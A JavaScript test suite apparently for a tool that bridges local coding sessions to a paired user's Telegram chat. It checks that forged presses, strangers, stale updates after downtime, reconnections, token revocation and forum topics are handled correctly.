    const { topics } = tg.chats.get(ADA.id), wasAway = (n) => until(() => tg.bots(ADA, topic).filter((m) => /^Your computer was away when you wrote this/.test(m.text)).length === n, "a word about it");
    for (const [i, text] of ["Green", "/delete"].entries()) {
      await away(() => tg.says(ADA, text, { topic }));
      await wasAway(i + 1);
    }
    assert.deepEqual([/Question 1/.test(one.text), buttons(one)[0], a.done], [true, "○ Red", false]);
    x.core.turnOff("atlas");
    await until(() => !x.chat.threads.size && /^Ended/.test(topics.get(topic).name), "the end");
    await away(() => tg.says(ADA, "Are you there?", { topic }));
    await wasAway(3);
    await away(() => tg.says(ADA, "/delete", { topic }));
    await until(() => !topics.has(topic), "the thread to go");
  });

  // ---- who, when, and once

  test("only a paired person's own words and taps count", async (t) => {
    const x = await shared(t), { tg, s, topic } = x, a = s.asks({}), one = await asked(x), group = { id: -100123, type: "supergroup" };
    const forged = (who, m, q = {}) => tg.presses(who, { ...one, ...m }, "Allow once", q);
    const nobody = [
      forged(EVE), forged(EVE, { chat: { id: EVE.id, type: "private" } }), forged(ADA, { chat: group }), forged({ ...ADA, is_bot: true }), forged(ADA, { chat: { id: EVE.id, type: "private" } }),
      forged(ADA, {}, { from: undefined }), forged(ADA, {}, { message: undefined, inline_message_id: "1" }),
    ];
    const says = (who, more) => { tg.news("message", { message_id: ++tg.n, from: who, chat: { id: who.id, type: "private" }, date: Math.floor(tg.now() / 1000), text: "Not me", message_thread_id: topic, is_topic_message: true, ...more }); };
    says(ADA, { chat: group });
    says(ADA, { chat: { id: EVE.id, type: "private" } });
    for (const more of [{ sender_chat: group }, { sender_business_bot: BOT }, { business_connection_id: "1" }, { guest_query_id: "1" }, { guest_bot_caller_user: ADA }, { is_from_offline: true }, { message_id: 0 }]) says(ADA, more);
    says({ ...ADA, is_bot: true });
    says(BOT, { chat: { id: ADA.id, type: "private" } });
    tg.news("message", { message_id: ++tg.n, from: ADA, chat: { id: ADA.id, type: "private" }, date: Math.floor(tg.now() / 1000), pinned_message: tg.sent(one) });
    tg.says(EVE, "yes");
    tg.says(EVE, "allow");
    await tg.wait(EVE, /^This bot only talks to the person it belongs to\.$/);
    tg.says(ADA, "yes", { topic });
    await x.last(/^Nothing was done: a yes or no in words doesn't count here\./);
    await sleep(60);
    assert.deepEqual([a.done, s.messages(), tg.bots(EVE).length, nobody.filter((q) => q.answer).length], [false, [], 1, 0]);
    // What a button says about itself is worth nothing either.
    for (const data of [":", "x:allow", "__proto__:pick:0:0", `${"a".repeat(12)}:pick:0:0`, "constructor", "to", `to:${one.message_id}:${topic}:1`]) {
      const q = tg.presses(ADA, one, "", { data });
      await until(() => q.answer, `an answer to ${data}`);
    }
    assert.equal(a.done, false);
    // Nor what somebody does who was paired.
    s.question(colour, checks);
    const form = await asked(x), before = [form.text, tg.all(ADA).length];
    x.store.revoke(x.store.data.people[0].id);
    const gone = [forged(ADA), tg.presses(ADA, form, "○ Red"), tg.presses(ADA, s.head(), "", { data: "stop" })];
    await sleep(60);
    assert.deepEqual([a.done, gone.map((q) => !!q.answer), form.text, tg.all(ADA).length], [false, [false, false, false], ...before]);
    tg.says(ADA, "Red", { topic });
    await x.last(/^This bot only talks to the person it belongs to\.$/);
    assert.deepEqual([form.text, s.got.some((m) => m.t === "stop")], [before[0], false]);
  });

  test("strangers can't get in the way, however many they are", async (t) => {
    const x = await shared(t, { ms: { pace: 200 } }), { tg, s, topic, chat } = x, crowd = Array.from({ length: 150 }, (_, i) => ({ id: 5000 + i, is_bot: false, first_name: "Somebody" }));
    chat.pair();
    for (const who of crowd) tg.says(who, "hello");
    const began = performance.now(), a = s.asks({}), one = await asked(x);
    tg.presses(ADA, one, "Allow once");
    assert.deepEqual(await a.result, { how: "allowed" });
    assert.ok(performance.now() - began < 1500, "they aren't waited for");
    await sleep(100);
    assert.equal(chat.pairing.asked.size, 10, "numbers for ten at most");
    assert.ok(tg.count("sendMessage") < 30 && x.service.paces.get("strangers").line.length <= 10, "and few answers to the others");
    tg.says(ADA, "Still here", { topic });
    await until(() => s.messages().length, "the message");
  });

  test("the same update twice is one, also when Telegram never hears that the first arrived", async (t) => {
    const x = await shared(t), { tg, s, topic, service } = x;
    tg.fault("getUpdates", "lost", 2); // the answer with the message in it, and once more
    tg.says(ADA, "Once", { topic });
    await until(() => s.messages().length, "the message");
    await until(() => tg.queue.length === 0, "Telegram to know that all of it arrived");
    // Before a stop, the last of it may not have been confirmed. It comes again then.
    const again = tg.says(ADA, "Twice", { topic });
    await until(() => s.messages().length === 2, "the second message");
    service.stop();
    tg.queue.unshift({ update_id: tg.update, message: tg.sent(again) });
    service.start();
    await sleep(80);
    const other = new Set(service.seen);
    service.seen.clear(); // as if this were another process
    tg.queue.unshift({ update_id: tg.update, message: tg.sent(again) });
    tg.waiting?.look();
    await until(() => tg.queue.length === 0, "it to be taken again");
    await sleep(40);
    assert.deepEqual([s.messages(), other.size > 1], [["Once", "Twice"], true]);
    for (const [i, c] of tg.calls.entries()) if (c.method === "getUpdates" && c.args?.offset) assert.ok(tg.calls.slice(0, i).some((b) => b.method === "getUpdates"), "nothing is confirmed that hasn't been fetched");
  });

  test("an update is confirmed only once it has been passed on", async (t) => {
    const x = await shared(t), { tg, s, topic } = x, early = [];
    tg.onConfirm = (u) => { if (u.message?.text && !s.messages().includes(u.message.text)) early.push(u.message.text); };
    for (const n of [1, 2, 3, 4, 5]) {
      tg.says(ADA, `Number ${n}`, { topic });
      if (n % 2) await sleep(15);
    }
    await until(() => s.messages().length === 5, "all of them");
    await until(() => tg.queue.length === 0, "the confirmation");
    assert.deepEqual([early, s.messages()], [[], [1, 2, 3, 4, 5].map((n) => `Number ${n}`)], "and in order");
  });

  for (const hours of [0, 3, -26]) {
    test(`what waited while this computer was away isn't acted on, with a clock that is ${hours} hours off`, async (t) => {
      const x = await shared(t, { telegram: { skew: -hours * HOUR } }), { tg, s, topic, service } = x;
      s.works();
      await until(() => s.head().reply_markup, "a Stop button");
      const head = structuredClone(s.head()), a = s.asks({}), one = await asked(x);
      assert.ok(Math.abs(one.entities.find((e) => e.type === "date_time").unix_time * 1000 - tg.now() - 60e3) < 3000, "the time in it is the one that people have");
      await until(() => tg.waiting, "a request for news");
      service.stop();
      const q = tg.presses(ADA, one, "Allow once");
      tg.says(ADA, "Go on", { topic });
      tg.says(ADA, "Go on, all of you");
      tg.presses(ADA, head, "Stop");
      tg.later(10 * 60e3); // ten minutes later
      service.start();
      await x.last(/^Your computer was away when you wrote this/);
      await tg.wait(ADA, /^Your computer was away when you wrote this/, 0);
      await until(() => tg.bots(ADA, topic).filter((m) => AWAY.test(m.text)).length === 2, "a word about the button, and one about the stop");
      assert.deepEqual([q.answer, a.done, s.got], [undefined, false, []]);
      tg.says(ADA, "Only the docs", { topic });
      await until(() => s.messages().length, "a message that isn't late");
      assert.deepEqual([await a.result, s.messages()], [{ how: "denied" }, ["Only the docs"]]);
      const b = s.asks({});
      await answered(tg.presses(ADA, await asked(x), "Allow once"));
      assert.deepEqual(await b.result, { how: "allowed" });
    });
  }

  test("the first news after a start is late, whatever it is", async (t) => {
    const x = await setUp(t), { tg } = x;
    tg.presses(ADA, { chat: { id: ADA.id, type: "private" }, message_id: 7, date: 0 }, "", { data: "aaaaaaaaaaaa:allow" });
    await x.session();
    await until(() => [...tg.queries.values()][0].answer, "an answer");
    assert.match([...tg.queries.values()][0].answer.text, /^Your computer was away when you chose this/);
  });

  test("news that arrived just as it was stopped is still late when it comes again", async (t) => {
    const x = await shared(t), { tg, s, service } = x, a = s.asks({}), one = await asked(x), { telegram } = service, { call } = telegram;
    service.stop();
    const q = tg.presses(ADA, one, "Allow once");
    tg.later(10 * 60e3);
    telegram.call = async function (...of) {
      const got = await call.apply(this, of);
      if (of[0] === "getUpdates") {
        service.stop();
        telegram.call = call;
      }
      return got;
    };
    service.start();
    await until(() => telegram.call === call, "the news");
    service.start();
    await tooLate(x, q);
    assert.equal(a.done, false);
  });

  for (const [how, telegram] of [["a hundred things at a time", {}], ["no more than fits into an answer", { most: 1.2e6 }]]) {
    test(`when Telegram has more to tell than it does at once (${how}), all of that is late`, async (t) => {
      const x = await shared(t, { telegram }), { tg, s, topic, service } = x, a = s.asks({}), one = await asked(x);
      service.stop();
      const big = telegram.most ? "x".repeat(200e3) : "";
      for (let i = 0; i < (big ? 8 : 130); i++) tg.news("message", { message_id: ++tg.n, from: EVE, chat: { id: EVE.id, type: "private" }, date: Math.floor(tg.now() / 1000), photo: [], caption: big });
      const q = tg.presses(ADA, one, "Allow once");
      tg.later(10 * 60e3);
      service.start();
      await tooLate(x, q);
      assert.equal(a.done, false);
      await until(() => tg.waiting, "a request for news");
      tg.presses(ADA, one, "Deny");
      assert.deepEqual([await a.result, topic > 0], [{ how: "denied" }, true]);
    });
  }

  test("what Telegram still had after an answer that got lost is late as well", async (t) => {
    // Whoever asks for the same twice in a moment is told only the first of it, as if that were all.
    const x = await shared(t, { telegram: { second: 200 }, ms: { second: 200, again: 2 } }), { tg, s, service } = x, a = s.asks({}), one = await asked(x);
    service.stop();
    tg.says(EVE, "hello");
    const q = tg.presses(ADA, one, "Allow once");
    tg.later(10 * 60e3);
    tg.fault("getUpdates", "lost");
    service.start();
    await tooLate(x, q);
    assert.equal(a.done, false);
  });

  test("a press that waited at Telegram's is late, however long it takes to hear of it", async (t) => {
    const x = await shared(t), { tg, s, service } = x, a = s.asks({}), one = await asked(x);
    await until(() => tg.waiting, "a request for news");
    service.stop();
    const q = tg.presses(ADA, one, "Allow once");
    tg.later(10 * 60e3);
    tg.fault("getUpdates", "late"); // on its way for three of Telegram's seconds
    service.start();
    await tooLate(x, q);
    assert.equal(a.done, false);
  });

  // Each of these has a computer of its own, or the news of one would tell more about when the next button was pressed than there is to know at home.
  test("the first tap decides if there was time to read, and doesn't if there was none", async (t) => {
    const yes = { how: "allowed" }, soon = "That request had only just appeared, so nothing was done. Choose again.";
    const world = async (ask, how = DAEMON) => {
      const x = await shared(t, how), a = await ask(x.s, x.tg), one = await asked(x);
      const tap = async (seconds, label) => {
        await sleep(seconds * 1000);
        const q = x.tg.presses(ADA, one, label);
        await until(() => a.done || q.answer?.text, "something to come of it");
        return q.answer?.text || a.result;
      };
      return { ...x, tap };
    };
    // Telegram's dates are in whole seconds, so it matters where in one of them something happens. A request is there about 270 ms after it was asked.
    const at = (tg, ms) => sleep((ms - (tg.now() % 1000) + 1000) % 1000);
    const asks = (s) => s.asks({}), first = async (seconds, label, ask, what, how) => assert.deepEqual(await (await world(ask, how)).tap(seconds, label), what, `${label} after ${seconds} s`);
    await Promise.all([
      first(0.9, "Allow once", async (s, tg) => { await at(tg, 780); return s.asks({}); }, yes), // in the same second
      first(2, "Allow once", asks, yes),
      first(4, "Deny", asks, { how: "denied" }),
      first(6, "Answer at the computer", asks, null),
      first(3, "Blue", (s) => s.question(colour), { how: "answered", answers: { "Which colour?": "Blue" }, choices: [{ picked: [1] }] }),
      // After a request for news that ended without any: Telegram lets one wait for 25 of its seconds.
      first(3.5, "Allow once", asks, yes, { ...DAEMON, telegram: { second: 100, pace: 1000 }, ms: { second: 100 } }),
      world(asks).then(async ({ tap }) => assert.deepEqual([await tap(0, "Allow once"), await tap(2, "Allow once")], [soon, yes])),
      world(async (s, tg) => { await at(tg, 230); return s.asks({}); }).then(async ({ tg, tap }) => {
        // The connection ends just then, and it takes a while to hear of it. That would have been time enough to read, but nobody knows when it was.
        await until(() => tg.waiting, "a request for news");
        tg.late = 1010;
        tg.fault("getUpdates", "late");
        tg.server.closeAllConnections();
        assert.equal(await tap(0, "Allow once"), soon);
        tg.slow = 0; // nobody could have answered that press at once
      }),
      // Or an answer of Telegram's is on its way for long: the one that tells about the button, or the one before that.
      ...["", "hello"].map((before) => world(async (s, tg) => {
        tg.late = 2000;
        await until(() => tg.waiting, "a request for news");
        await at(tg, 460);
        tg.fault("getUpdates", "late");
        tg.says(EVE, "/start");
        await until(() => tg.waiting && tg.calls.some((c) => c.how === "late"), "the next one");
        if (before) tg.says(EVE, before);
        return s.asks({});
      }).then(async ({ tg, tap }) => {
        assert.equal(await tap(0.35, "Allow once"), soon); // in the next second
        tg.slow = 0; // nobody could have answered that press at once
      })),
    ]);
  });

  test("after the computer slept it connects again at once: the connection that it had only looks open", async (t) => {
    // Until it wakes up, its clock and Telegram's are ten minutes behind the one that the bridge goes by.
    let behind = -10 * 60e3;
    const x = await shared(t, { telegram: { skew: behind }, options: { now: () => Date.now() + behind } }), { tg, s, topic } = x;
    tg.fault("getUpdates", "silent");
    tg.says(EVE, "hello");
    await until(() => tg.calls.some((c) => c.how === "silent"), "a request that nobody answers");
    tg.says(ADA, "Go on", { topic });
    await sleep(60);
    const woke = performance.now();
    behind = tg.skew = 0;
    await x.last(/^Your computer was away when you wrote this/);
    assert.ok(performance.now() - woke < 1500);
    assert.deepEqual(s.messages(), []);
  });

  test("what was pressed while the computer slept is late, although it was asking for news all the time", async (t) => {
    let behind = -10 * 60e3;
    const x = await shared(t, { telegram: { skew: behind }, options: { now: () => Date.now() + behind }, ms: { beat: 10e3 } }), { tg, s } = x, a = s.asks({}), one = await asked(x);
    await until(() => tg.waiting, "a request for news");
    await sleep(30);
    behind = tg.skew = 0;
    assert.match((await alerts(tg.presses(ADA, one, "Allow once"))).text, /^Your computer was away when you chose this/);
    await until(() => tg.waiting, "a request for news");
    assert.equal(a.done, false);
    tg.presses(ADA, one, "Allow once");
    assert.deepEqual(await a.result, { how: "allowed" });
  });

  test("when this computer's clock is set, what comes after that is still on time", async (t) => {
    for (const [from, beat] of [[-3 * HOUR, 10e3], [26 * HOUR, 10e3], [-3 * HOUR, 40]]) {
      let off = from;
      const x = await shared(t, { options: { now: () => Date.now() + off }, ms: { beat } }), { tg, s, topic } = x, a = s.asks({}), one = await asked(x);
      await until(() => tg.waiting, "a request for news");
      off = 0;
      tg.presses(ADA, one, "Allow once");
      assert.deepEqual(await a.result, { how: "allowed" });
      await until(() => tg.waiting, "a request for news");
      tg.says(ADA, "On time", { topic });
      await until(() => s.messages().length, "the message");
    }
  });

  // ---- the connection

  test("one lost request is nothing, and through a longer break it says so and goes on trying", async (t) => {
    const x = await shared(t), { tg, s, said, lines } = x, logged = () => lines.flatMap((l) => /not connected \((\w+)\)/.exec(l)?.[1] ?? []);
    tg.fault("getUpdates", "cut");
    tg.says(EVE, "wakes it up");
    await tg.wait(EVE, /only talks/);
    assert.deepEqual(said, ["connecting", "on"]);
    tg.down = true;
    tg.server.closeAllConnections();
    await until(() => said.length === 3, "the word that it's gone");
    assert.deepEqual([said[2], x.chat.status().text], ["connecting Telegram can't be reached. Trying again.", "Telegram can't be reached. Trying again."]);
    s.says("Still **there**.");
    s.done();
    await sleep(150);
    tg.down = false;
    await x.last(/Still there/);
    const codes = logged();
    assert.ok(said.at(-1) === "on" && codes.length && new Set(codes).size === codes.length, `each reason once: ${codes}`);
    for (const time of ["the first time", "the second time"]) {
      const n = logged().length;
      for (const status of [502, 500, 502, 500]) tg.fault("getUpdates", [status, "Bad Gateway"]);
      tg.server.closeAllConnections();
      await until(() => said.at(-1) === "connecting Telegram turned the connection down. Trying again.", "the word for that");
      await until(() => said.at(-1) === "on", "it to go on");
      assert.deepEqual(logged().slice(n).filter((c) => c.startsWith("HTTP")).sort(), ["HTTP_500", "HTTP_502"], time);
    }
  });

  test("the pauses between two tries grow, and are as long as Telegram wants", async (t) => {
    let where = "home";
    const x = await setUp(t, { ms: { again: 20, longest: 100 }, options: { nets: () => where } }), { tg } = x, tries = () => tg.calls.filter((c) => c.method === "getMe").map((c) => c.at);
    const naps = [], { nap } = x.service;
    x.service.nap = function (...of) { naps.push(of[1]); return nap.apply(this, of); };
    tg.fault("getMe", [500, "Internal Server Error"], 6);
    x.chat.pair();
    await x.on();
    assert.deepEqual(naps, [10, 20, 40, 50, 50, 50], "without the random part, which is up to as much again");
    const gaps = tries().slice(1).map((at, i) => at - tries()[i]);
    assert.ok(gaps.length === 6 && gaps.every((gap, i) => gap > naps[i] - 2), gaps.map(Math.round).join());
    tg.slowDown("getUpdates", 10); // of its seconds: 200 ms
    tg.server.closeAllConnections();
    const n = tg.calls.length;
    await until(() => tg.calls.slice(n).some((c) => c.how === 429), "the refusal");
    const at = tg.calls.findLast((c) => c.how === 429).at;
    where = "train";
    await until(() => tg.calls.at(-1).at > at, "the next try");
    assert.ok(tg.calls.find((c) => c.at > at).at - at >= 195, "also in another network");
  });

  test("in another network, it connects again at once", async (t) => {
    let where = "home";
    const x = await shared(t, { options: { nets: () => where } }), { tg, said } = x;
    await until(() => tg.waiting, "a request for news");
    const n = tg.count("getMe");
    where = "train";
    tg.me.first_name = "Another name";
    await until(() => tg.count("getMe") > n, "a new connection");
    await until(() => tg.waiting, "a request for news");
    assert.deepEqual(said, ["connecting", "on"], "which nobody has to hear about");
    assert.equal(x.chat.status().bot, "Another name");
  });

  test("what is on its way when the network changes isn't sent twice", async (t) => {
    let where = "home";
    const x = await shared(t, { options: { nets: () => where } }), { tg, s, lines } = x;
    tg.late = 400;
    tg.fault("sendMessage", "late");
    s.says("Here.");
    s.done();
    const m = await x.last(/Here/), n = tg.count("getMe"); // it has arrived, and only Telegram knows
    where = "train";
    await until(() => tg.count("getMe") > n, "a new connection");
    await until(() => JSON.stringify(x.store.threads).includes(`"${m.message_id}"`), "the word that it has arrived");
    assert.deepEqual([x.seen(), lines.filter((l) => /couldn't/.test(l))], [["Here."], []]);
  });

  test("a request that nobody answers is given up", async (t) => {
    const x = await shared(t, { ms: { call: 1000 } }), { tg, s } = x;
    tg.fault("sendMessage", "silent");
    s.says("Here.");
    s.done();
    await until(() => x.lines.some((l) => /couldn't post \(TIMEOUT\)/.test(l)), "the word");
    assert.equal(tg.count("sendMessage"), 2, "it isn't repeated by the module: it may be there");
  });

  test("when its token isn't accepted any more it says what to do, and stops for good", async (t) => {
    const x = await shared(t), { tg, said, chat } = x;
    tg.fault("getUpdates", [401, "Unauthorized"], 2);
    tg.server.closeAllConnections();
    await until(() => said.at(-1) === "on" && said.length > 2, "it to go on after a short refusal");
    tg.token = "12345:another-token-that-is-not-a-real-one";
    tg.server.closeAllConnections();
    await until(() => chat.state === "refused", "the refusal");
    assert.match(said.at(-1), /^refused Telegram doesn't accept the bot's token any more: it was replaced, or the bot was deleted\. Set it up again: .*slash-rc(?:\.mjs)? telegram setup, in a terminal\.$/);
    assert.equal(x.service.life, null);
    const n = tg.calls.length;
    await sleep(120);
    assert.equal(tg.calls.length, n);
    tg.token = TOKEN;
    await x.session("borea");
    assert.equal(chat.state, "on", "sharing a session is worth another try");
  });

  test("of two computers with one bot, the newer one keeps it and the other says what to do", async (t) => {
    const x = await shared(t), { tg } = x, y = await setUp(t, { tg });
    await until(() => x.chat.state === "on" && tg.waiting, "the first");
    y.chat.pair();
    await until(() => x.chat.state === "refused", "one of them to let go");
    assert.match(x.said.at(-1), /^refused Another computer or program uses this bot, and Telegram tells only one of them what you write\. Each computer needs a bot of its own: .* telegram setup, in a terminal\.$/);
    await until(() => y.chat.state === "on", "the other one");
    const n = tg.count("getMe");
    await sleep(150);
    assert.deepEqual([tg.count("getMe"), y.chat.state], [n, "on"], "and that's the end of it");
  });

  test("a single conflict passes, and a bot that reports to an address on the web is left alone", async (t) => {
    const x = await shared(t), { tg, said } = x, conflict = [409, "Conflict: terminated by other getUpdates request; make sure that only one bot instance is running"];
    tg.fault("getUpdates", conflict, 2);
    tg.server.closeAllConnections();
    await until(() => said.includes("connecting Another computer or program uses this bot as well. Trying again."), "the word for that");
    await until(() => said.at(-1) === "on", "it to go on");
    tg.webhook = "https://bot.example.org/hook";
    tg.server.closeAllConnections();
    await until(() => x.chat.state === "refused", "the refusal");
    assert.match(said.at(-1), /^refused Another program uses this bot: Telegram sends what comes in to an address on the web\. Each computer needs a bot of its own: /);
    assert.equal(tg.webhook, "https://bot.example.org/hook");
  });

  test("it stops and starts as often as it is told to, and leaves nothing running", async (t) => {
    const x = await shared(t), { tg, s, service } = x;
    for (let i = 0; i < 5; i++) { service.start(); service.start(); service.stop(); service.stop(); }
    service.start();
    await until(() => tg.waiting, "a request for news");
    s.works();
    await until(() => tg.typing(ADA, s.topic()), "the word that it works");
    tg.fault("sendMessage", "silent");
    s.typed("Something that is being sent");
    await until(() => tg.calls.some((c) => c.how === "silent"), "a request that nobody answers");
    tg.says(ADA, "For whom?");
    await until(() => service.heard.size, "something to ask about");
    service.stop();
    await until(() => !tg.waiting, "the request to end");
    const n = tg.calls.length;
    await sleep(120);
    assert.deepEqual([tg.calls.length, service.telegram.open.size, service.jobs.size, service.working.size, service.heard.size], [n, 0, 0, 0, 0]);
    await assert.rejects(service.post(s.ref(), { kind: "text", from: "note", text: "hi" }), { code: "STOPPED" });
  });

  // ---- topics

  test("a topic that somebody deleted is started again", async (t) => {
    const x = await shared(t), { tg, s, topic } = x;
    tg.deletes(ADA, topic);
    s.says("Hello again.");
    s.done();
    await until(() => s.ref() && s.topic() !== topic, "another topic");
    const said = await tg.wait(ADA, /Hello again/);
    assert.equal(said.message_thread_id, s.topic());
    tg.says(ADA, "Fine", { topic: s.topic() });
    await until(() => s.messages().length, "a message from there");
    tg.says(ADA, "Hm", { topic }); // from an app that hasn't heard
    await sleep(60);
    assert.deepEqual(s.messages(), ["Fine"]);
  });

  test("threads that are switched on are for the next session, and for the others as soon as they have something to say", async (t) => {
    const x = await setUp(t, { telegram: { topics: false } }), { tg } = x, one = await x.session();
    one.works();
    await until(() => tg.typing(ADA, 0), "the bot to type");
    tg.me.has_topics_enabled = true;
    const two = await x.session("borea");
    assert.deepEqual([one.topic(), two.topic() > 0], [0, true]);
    tg.says(ADA, "Where are you?");
    const which = await tg.wait(ADA, /^Which session/, 0);
    assert.deepEqual(buttons(which), ["atlas", "borea"]);
    tg.presses(ADA, which, "atlas");
    await until(() => one.messages().length, "a message to the one without a thread");
    one.typed("Here now");
    const { message_thread_id: topic } = await tg.wait(ADA, /Here now/);
    assert.ok(topic > 0 && topic !== two.topic());
    await until(() => tg.typing(ADA, topic) && !tg.typing(ADA, 0), "it to type there, and no longer here");
    const n = () => tg.calls.filter((c) => c.method === "sendChatAction" && !c.args?.message_thread_id).length, had = n();
    await sleep(3 * FAST.typing);
    assert.equal(n(), had);
  });

  test("when topics are switched off for the bot it goes on without, and with them when they are back", async (t) => {
    const x = await shared(t), { tg, s, topic } = x;
    tg.me.has_topics_enabled = false;
    s.says("Without a topic.");
    s.done();
    const one = await tg.wait(ADA, /Without a topic/, 0);
    assert.equal(look(one), "*atlas*\nWithout a `topic.`".replace("`topic.`", "topic."));
    assert.equal(x.service.threads, false);
    assert.equal(tg.count("setMySettings"), 0, "that is up to them");
    tg.says(ADA, "I see", { to: one });
    await until(() => s.messages().length, "their answer to that");
    tg.me.has_topics_enabled = true;
    x.service.hurry(x.service.life);
    await until(() => x.service.threads, "it to notice");
    s.says("With one again.");
    s.done();
    const two = await tg.wait(ADA, /With one again/);
    assert.ok(two.message_thread_id && two.message_thread_id !== topic);
    // It looks whenever a session is shared, too.
    tg.me.has_topics_enabled = false;
    const other = await x.session("borea");
    assert.deepEqual([other.topic(), x.service.threads], [0, false]);
    tg.says(ADA, "Both of you?");
    const which = await tg.wait(ADA, /^Which session/, 0);
    assert.deepEqual(buttons(which), ["atlas", "borea"], "the one that is still in its thread, too");
    tg.presses(ADA, which, "atlas");
    await until(() => s.messages().at(-1) === "Both of you?", "a message to that one");
    s.says("Here as well.");
    s.done();
    await tg.wait(ADA, /^atlas\nHere as well/, 0);
  });

  test("where there are no topics, the message that is answered says which session is meant", async (t) => {
    const x = await setUp(t, { telegram: { topics: false } }), { tg } = x, one = await x.session();
    assert.equal(look(one.head()), "*atlas*\nExample Tool in `/work/atlas`\n*Ready*\n\nWhat you write here goes to the session. If several are here, reply to one of its messages.");
    tg.says(ADA, "There is only one");
    await until(() => one.messages().length, "a message without a doubt");
    const two = await x.session("borea"), lost = tg.says(ADA, "Which one?"), which = await tg.wait(ADA, /^Which session is that for\?/);
    assert.deepEqual([look(which), buttons(which), which.reply_to_message.message_id], ["*Which session is that for?*\nA reply to one of a session's messages goes straight there.", ["atlas", "borea"], lost.message_id]);
    tg.says(ADA, "You", { to: two.head() });
    await until(() => two.messages().length, "a message to the second");
    await answered(tg.presses(ADA, which, "atlas"));
    await until(() => /^Passed on to atlas\.$/.test(which.text), "the word that it's passed on");
    assert.deepEqual(one.messages(), ["There is only one", "Which one?"]);
    two.typed("Hello");
    two.says("Hi.");
    two.done();
    assert.equal(look(await tg.wait(ADA, /Hi\./)), "*borea*\nHi.");
    assert.equal(look(tg.find(ADA, /Hello/)), "*borea*\n*Typed at the computer*\n»Hello«");
    one.works();
    await until(() => buttons(one.head())[0] === "Stop" && tg.typing(ADA, 0), "the first message to say it, and the bot to type");
    await alerts(tg.presses(ADA, one.head(), "Stop"));
    assert.deepEqual([one, two].map((s) => s.got.some((m) => m.t === "stop")), [true, false]);
    tg.says(ADA, "And you", { to: tg.find(ADA, /Hi\./) });
    await until(() => two.messages().length === 2, "a message to the second, again");
    const a = one.question(colour, checks), form = await tg.wait(ADA, /2 questions/);
    assert.match(look(form), /Or reply to this message with an answer of your own\./);
    tg.says(ADA, "Green", { to: form });
    await until(() => /Question 2/.test(form.text), "the next question");
    tg.presses(ADA, form, "☐ Lint");
    await until(() => buttons(form)[1] === "☑ Lint", "the tick");
    tg.presses(ADA, form, "Back | Next".split(" | ")[1]);
    await until(() => buttons(form)[0] === "Send answers", "the end");
    tg.presses(ADA, form, "Send answers");
    assert.deepEqual((await a.result).answers, { "Which colour?": "Green", "What to check?": "Lint" });
    assert.deepEqual([one.messages(), two.messages(), tg.count("createForumTopic")], [["There is only one", "Which one?"], ["You", "And you"], 0]);
    // An answer to a message that isn't any session's says nothing about which one is meant.
    tg.says(ADA, "To both of you", { to: which });
    const again = await until(() => tg.bots(ADA).findLast((m) => m !== which && /^Which session/.test(m.text)), "the question again");
    const head = one.head();
    x.core.turnOff("atlas");
    await until(() => x.chat.threads.size === 1, "the end of the first");
    assert.equal(look(head).split("\n").at(-1), "Replies to its messages go nowhere now.");
    tg.presses(ADA, again, "atlas");
    await until(() => /^That session isn't shared any more, so your message went nowhere\.$/.test(again.text), "the word that it's too late for that");
    tg.says(ADA, "Then to you", { to: again });
    await until(() => two.messages().length === 3, "the only one that is left");
    tg.says(ADA, "/delete");
    await tg.wait(ADA, /^That deletes a thread, and there are none here\.$/);
    assert.deepEqual([one.messages().length, two.messages().at(-1)], [2, "Then to you"]);
  });

  test("where there are no topics, words answer the only thing that is asked once it's there, and not while it is on its way", async (t) => {
    const x = await setUp(t, { telegram: { topics: false }, ms: { pace: 150 } }), { tg, service } = x, s = await x.session();
    for (const n of [1, 2, 3, 4]) s.typed(`Line ${n}`);
    s.question(colour, checks);
    await until(() => service.forms.size, "the question to wait for its turn");
    tg.says(ADA, "For the session");
    await until(() => s.messages().length, "a message");
    const form = await tg.wait(ADA, /2 questions/);
    assert.match(look(form), /Question 1 of 2[^]*Or write an answer of your own here\./);
    tg.says(ADA, "Green");
    await until(() => /Question 2/.test(form.text), "the next question");
    assert.deepEqual(s.messages(), ["For the session"]);
  });

  test("where there are no topics, a reply to something of one's own is no answer to what is asked, whether they are asked which session it's for or not", async (t) => {
    const x = await setUp(t, { ...DAEMON, telegram: { ...DAEMON.telegram, topics: false } }), { tg } = x, s = await x.session(), mine = tg.says(ADA, "Leave the backups alone"), still = /^Passed on as a message\. The request is still open\.$/;
    await until(() => s.messages().length, "the message");
    const a = s.asks({});
    await tg.wait(ADA, /npm test/);
    await sleep(1700);
    tg.says(ADA, "No, as I wrote", { to: mine });
    await tg.wait(ADA, still);
    await x.session("borea");
    tg.says(ADA, "All of them", { to: mine });
    const which = await tg.wait(ADA, /^Which session/);
    tg.presses(ADA, which, "atlas");
    await until(() => still.test(which.text), "the word that it's passed on");
    assert.deepEqual([a.done, s.messages()], [false, ["Leave the backups alone", "No, as I wrote", "All of them"]]);
  });

  // ---- what is written outside of any thread

  test("what is written outside of any thread goes where they say it should", async (t) => {
    const x = await shared(t), { tg, s } = x, other = await x.session("borea"), asks = (n) => until(() => tg.bots(ADA, 0).filter((m) => /^Which session/.test(m.text))[n], "the question");
    const lost = tg.says(ADA, "And which one is this?"), one = await asks(0);
    assert.deepEqual([look(one), buttons(one), one.reply_to_message.message_id], ["*Which session is that for?*\nWhat you write in a session's thread goes straight there.", ["atlas", "borea"], lost.message_id]);
    assert.deepEqual([s.messages(), other.messages()], [[], []], "nobody guesses");
    const twice = [tg.presses(ADA, one, "borea"), tg.presses(ADA, one, "atlas")];
    for (const q of twice) await answered(q);
    await until(() => !one.reply_markup, "the word that it's passed on");
    assert.deepEqual([look(one), s.messages(), other.messages()], ["Passed on to *borea*.", [], ["And which one is this?"]], "once, and that's what it says");
    other.typed("And which one is this?", "phone");
    other.says("This is borea.");
    other.done();
    await tg.wait(ADA, /This is borea/, other.topic());
    assert.equal(tg.bots(ADA, other.topic()).length, 2, "what they wrote isn't repeated in the thread");

    // A long text comes in parts.
    for (const n of [1, 2, 3]) tg.says(ADA, `Part ${n}`);
    const three = await asks(0);
    assert.equal(look(three), "*Which session are these 3 messages for?*\nWhat you write in a session's thread goes straight there.");
    tg.presses(ADA, three, "atlas");
    await until(() => s.messages().length === 3, "all three");
    assert.deepEqual(s.messages(), ["Part 1", "Part 2", "Part 3"]);
    await until(() => !three.reply_markup, "the word that they're passed on");

    // What there's to say about it takes the question's place.
    tg.says(ADA, "/stop");
    const stop = await asks(0);
    tg.presses(ADA, stop, "atlas");
    await until(() => stop.text === "Example isn't working right now.", "what became of it");
    // Not a question: what can't be passed on, and what the app says by itself.
